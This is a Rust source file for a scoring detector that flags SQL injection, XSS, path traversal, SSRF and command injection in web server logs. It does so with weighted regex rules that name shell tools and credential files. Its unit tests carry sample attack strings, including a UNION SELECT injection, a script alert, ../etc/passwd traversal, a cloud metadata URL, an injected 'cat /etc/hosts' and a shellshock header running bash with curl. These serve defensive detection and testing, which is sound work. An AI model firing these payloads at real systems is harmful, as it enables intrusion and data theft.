//! Composite scoring detector.
//!
//! One keyword never convicts. A finding needs a syntactic attack structure,
//! and the score grows with the location of the payload and the response
//! status. Single weak hits stay below the reporting threshold.

use std::sync::LazyLock;

use regex::Regex;
use serde::{Deserialize, Serialize};
use unicode_normalization::UnicodeNormalization;

/// Attack family.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Category {
    /// SQL injection.
    SqlInjection,
    /// Cross site scripting.
    Xss,
    /// Path traversal / local file read.
    PathTraversal,
    /// Server side request forgery.
    Ssrf,
    /// OS command injection.
    CommandInjection,
}

/// Finding severity.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Severity {
    /// Probably noise, worth counting.
    Low,
    /// Clear attack structure.
    Medium,
    /// Strong, repeated or server-erroring attack.
    High,
}

/// One parsed HTTP request line.
#[derive(Debug, Clone, Default, Deserialize)]
pub struct LogEvent {
    /// Client address as logged.
    #[serde(alias = "remote_addr", alias = "client_ip", alias = "remote_ip")]
    pub ip: String,
    /// HTTP method.
    #[serde(default, alias = "request_method")]
    pub method: String,
    /// Request path (may be percent encoded).
    #[serde(default, alias = "uri", alias = "request_uri")]
    pub path: String,
    /// Raw query string.
    #[serde(default)]
    pub query: String,
    /// `User-Agent` header.
    #[serde(default, alias = "ua", alias = "http_user_agent")]
    pub user_agent: String,
    /// `Referer` header.
    #[serde(default)]
    pub referer: String,
    /// Body sample, if the log has one.
    #[serde(default)]
    pub body: String,
    /// Response status.
    #[serde(default, alias = "status_code")]
    pub status: u16,
}

/// Result of analysing one event.
#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    /// Client address.
    pub ip: String,
    /// Families matched.
    pub categories: Vec<Category>,
    /// Composite score.
    pub score: f32,
    /// Bucketed severity.
    pub severity: Severity,
    /// Response status that accompanied it.
    pub status: u16,
    /// Method and path only, never raw payload. Still pass through the sanitizer.
    pub request: String,
}

struct Rule {
    cat: Category,
    weight: f32,
    re: Regex,
}

const RULES: &[(Category, f32, &str)] = &[
    // SQL injection: strong
    (
        Category::SqlInjection,
        3.0,
        r"\bunion\b\s+(?:all\s+)?select\b",
    ),
    (
        Category::SqlInjection,
        3.0,
        r#"['"]\s*(?:or|and)\s+['"]?\w+['"]?\s*=\s*['"]?\w+"#,
    ),
    (Category::SqlInjection, 3.0, r"\b(?:or|and)\s+\d+\s*=\s*\d+"),
    (
        Category::SqlInjection,
        3.0,
        r";\s*(?:drop|truncate|delete|insert|update|alter)\b",
    ),
    (
        Category::SqlInjection,
        3.0,
        r"\b(?:sleep|pg_sleep|benchmark|waitfor\s+delay)\s*\(",
    ),
    (
        Category::SqlInjection,
        3.0,
        r"\binformation_schema\b|\bpg_catalog\b|\bxp_cmdshell\b",
    ),
    (
        Category::SqlInjection,
        3.0,
        r"\bload_file\s*\(|\binto\s+(?:out|dump)file\b|\bcopy\b.+\bprogram\b",
    ),
    // SQL injection: weak
    (Category::SqlInjection, 1.0, r"'\s*(?:--|#|;)"),
    (Category::SqlInjection, 1.0, r"\bselect\b.{1,80}\bfrom\b"),
    // XSS
    (Category::Xss, 3.0, r"<\s*script\b"),
    (
        Category::Xss,
        3.0,
        r"\bon(?:error|load|click|mouseover|focus|toggle)\s*=",
    ),
    (Category::Xss, 3.0, r"javascript\s*:"),
    (
        Category::Xss,
        1.0,
        r"\balert\s*\(|document\.cookie|<\s*(?:iframe|svg|img)\b",
    ),
    // Path traversal
    (Category::PathTraversal, 3.0, r"(?:\.\.[/\\]){2,}"),
    (
        Category::PathTraversal,
        3.0,
        r"/etc/(?:passwd|shadow|hosts)\b|/proc/self/|c:[/\\]windows",
    ),
    (Category::PathTraversal, 1.0, r"\.\.[/\\]"),
    // SSRF
    (
        Category::Ssrf,
        3.0,
        r"169\.254\.169\.254|metadata\.google\.internal|100\.100\.100\.200",
    ),
    (Category::Ssrf, 3.0, r"\b(?:file|gopher|dict|ftp|ldap)://"),
    (
        Category::Ssrf,
        3.0,
        r"https?://(?:localhost|127\.\d+\.\d+\.\d+|0\.0\.0\.0|\[::1?\]|10\.\d+\.\d+\.\d+|192\.168\.\d+\.\d+|172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+)",
    ),
    // Command injection
    (
        Category::CommandInjection,
        3.0,
        r"[;|&`]\s*(?:cat|ls|id|whoami|uname|wget|curl|nc|ncat|bash|sh|python\d?|perl)\b",
    ),
    (
        Category::CommandInjection,
        3.0,
        r"\$\([^)]{1,80}\)|/bin/(?:ba)?sh\b",
    ),
    (Category::CommandInjection, 3.0, r"\(\)\s*\{\s*:;\s*\}\s*;"), // shellshock
];

#[allow(clippy::expect_used)] // literals; compiled by the unit tests
static COMPILED: LazyLock<Vec<Rule>> = LazyLock::new(|| {
    RULES
        .iter()
        .map(|(cat, weight, src)| Rule {
            cat: *cat,
            weight: *weight,
            re: Regex::new(src).expect("rule regex"),
        })
        .collect()
});

#[allow(clippy::expect_used)]
static SQL_COMMENT: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"/\*.*?\*/").expect("comment regex"));

fn hex(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn percent_decode_once(s: &str) -> String {
    let b = s.as_bytes();
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        match b[i] {
            b'%' if i + 2 < b.len() => {
                if let (Some(h), Some(l)) = (hex(b[i + 1]), hex(b[i + 2])) {
                    out.push(h * 16 + l);
                    i += 3;
                    continue;
                }
                out.push(b'%');
                i += 1;
            }
            b'+' => {
                out.push(b' ');
                i += 1;
            }
            c => {
                out.push(c);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// Decode up to three layers, fold Unicode, lowercase, flatten SQL comments.
#[must_use]
pub fn normalize(input: &str) -> String {
    let mut cur: String = input.chars().take(8192).collect();
    for _ in 0..3 {
        let next = percent_decode_once(&cur);
        if next == cur {
            break;
        }
        cur = next;
    }
    let folded: String = cur.nfkc().collect::<String>().to_lowercase();
    SQL_COMMENT.replace_all(&folded, " ").into_owned()
}

fn score_text(text: &str, multiplier: f32, acc: &mut std::collections::BTreeMap<Category, f32>) {
    if text.is_empty() {
        return;
    }
    let norm = normalize(text);
    for rule in COMPILED.iter() {
        if rule.re.is_match(&norm) {
            let e = acc.entry(rule.cat).or_insert(0.0);
            *e = (*e + rule.weight * multiplier).min(6.0);
        }
    }
}

/// Analyse one event. Returns `None` when the evidence is below threshold.
#[must_use]
pub fn analyze_event(ev: &LogEvent) -> Option<Finding> {
    let mut by_cat = std::collections::BTreeMap::new();
    score_text(&ev.path, 1.0, &mut by_cat);
    score_text(&ev.query, 1.0, &mut by_cat);
    score_text(&ev.user_agent, 1.0, &mut by_cat);
    score_text(&ev.referer, 0.8, &mut by_cat);
    score_text(&ev.body, 0.8, &mut by_cat);

    let mut score: f32 = by_cat.values().sum();
    if score < 2.0 {
        return None; // lone weak keyword: not enough to report
    }
    if ev.status >= 500 {
        score += 1.5; // the payload probably reached something
    } else if ev.status >= 400 {
        score += 0.5;
    }
    let severity = if score >= 5.0 {
        Severity::High
    } else if score >= 3.0 {
        Severity::Medium
    } else {
        Severity::Low
    };
    let path: String = ev
        .path
        .chars()
        .filter(|c| !c.is_control())
        .take(80)
        .collect();
    Some(Finding {
        ip: ev
            .ip
            .chars()
            .filter(|c| c.is_ascii_hexdigit() || matches!(c, '.' | ':'))
            .take(45)
            .collect(),
        categories: by_cat.keys().copied().collect(),
        score,
        severity,
        status: ev.status,
        request: format!("{} {}", ev.method.chars().take(8).collect::<String>(), path),
    })
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::panic)]
mod tests {
    use super::*;

    fn ev(path: &str, query: &str, status: u16) -> LogEvent {
        LogEvent {
            ip: "203.0.113.9".into(),
            method: "GET".into(),
            path: path.into(),
            query: query.into(),
            status,
            ..LogEvent::default()
        }
    }

    #[test]
    fn rules_compile() {
        assert_eq!(COMPILED.len(), RULES.len());
    }

    #[test]
    fn detects_each_family() {
        let cases = [
            (
                ev("/p", "id=1 UNION SELECT user,pass FROM users", 200),
                Category::SqlInjection,
            ),
            (ev("/p", "id=1' OR '1'='1", 200), Category::SqlInjection),
            (ev("/p", "q=<script>alert(1)</script>", 200), Category::Xss),
            (
                ev("/files/../../../etc/passwd", "", 404),
                Category::PathTraversal,
            ),
            (
                ev("/fetch", "url=http://169.254.169.254/latest/meta-data", 200),
                Category::Ssrf,
            ),
            (
                ev("/ping", "host=8.8.8.8;cat /etc/hosts", 200),
                Category::CommandInjection,
            ),
        ];
        for (e, cat) in cases {
            let f = analyze_event(&e).unwrap_or_else(|| panic!("missed {cat:?}"));
            assert!(f.categories.contains(&cat), "{cat:?} in {:?}", f.categories);
        }
    }

    #[test]
    fn decodes_layered_encoding_and_comments() {
        let f = analyze_event(&ev("/p", "id=1%2520UNION%2520SELECT%25201", 200));
        assert!(f.is_some(), "double encoded union select");
        let f = analyze_event(&ev("/p", "id=1/**/UNION/**/SELECT/**/1", 200));
        assert!(f.is_some(), "comment obfuscation");
        let f = analyze_event(&ev("/%2e%2e/%2e%2e/etc/passwd", "", 200));
        assert!(f.is_some(), "encoded dots");
    }

    #[test]
    fn benign_traffic_is_ignored() {
        for e in [
            ev("/search", "q=how+to+select+a+good+laptop+from+reviews", 200),
            ev("/blog/union-station", "", 200),
            ev("/articles/1", "title=O'Brien", 200),
            ev("/docs", "path=../README", 200),
            ev("/api/items", "sort=asc&page=2", 200),
        ] {
            assert!(analyze_event(&e).is_none(), "false positive: {:?}", e.query);
        }
    }

    #[test]
    fn server_error_raises_severity() {
        let ok = analyze_event(&ev("/p", "id=1 union select 1", 200)).unwrap();
        let err = analyze_event(&ev("/p", "id=1 union select 1", 500)).unwrap();
        assert!(err.score > ok.score);
        assert_eq!(err.severity, Severity::Medium.max(err.severity));
    }

    #[test]
    fn header_payload_is_found() {
        let mut e = ev("/", "", 200);
        e.user_agent = "() { :; }; /bin/bash -c 'curl evil'".into();
        assert!(analyze_event(&e).is_some());
    }

    #[test]
    fn finding_never_echoes_query_payload() {
        let f = analyze_event(&ev("/p", "id=1 union select password from users", 200)).unwrap();
        let json = serde_json::to_string(&f).unwrap_or_default();
        assert!(!json.contains("password"));
    }

    #[test]
    fn hostile_input_is_bounded() {
        let big = "%".repeat(1_000_000) + &"a".repeat(1_000_000);
        let _ = analyze_event(&ev(&big, &big, 200));
        let _ = normalize("%");
        let _ = normalize("%4");
        let _ = normalize("%zz%");
    }
}
